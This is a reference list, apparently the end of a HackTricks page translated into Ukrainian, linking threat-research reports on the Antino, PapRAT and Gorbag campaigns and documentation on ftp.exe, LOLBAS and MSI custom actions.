- [11] [Cisco Talos — ланцюжок доставки UAT-11587 і бекдор Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs — BITTER розширює свій арсенал за допомогою PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn — команда ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS — Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn — тип спеціальної дії 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn — Параметри обробки результатів користувацьких дій](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin — Горбаг: орки на кордоні (технічний звіт)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Дослідження ESET — Горбаг: орки на кордоні збирають розвіддані в Україні](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
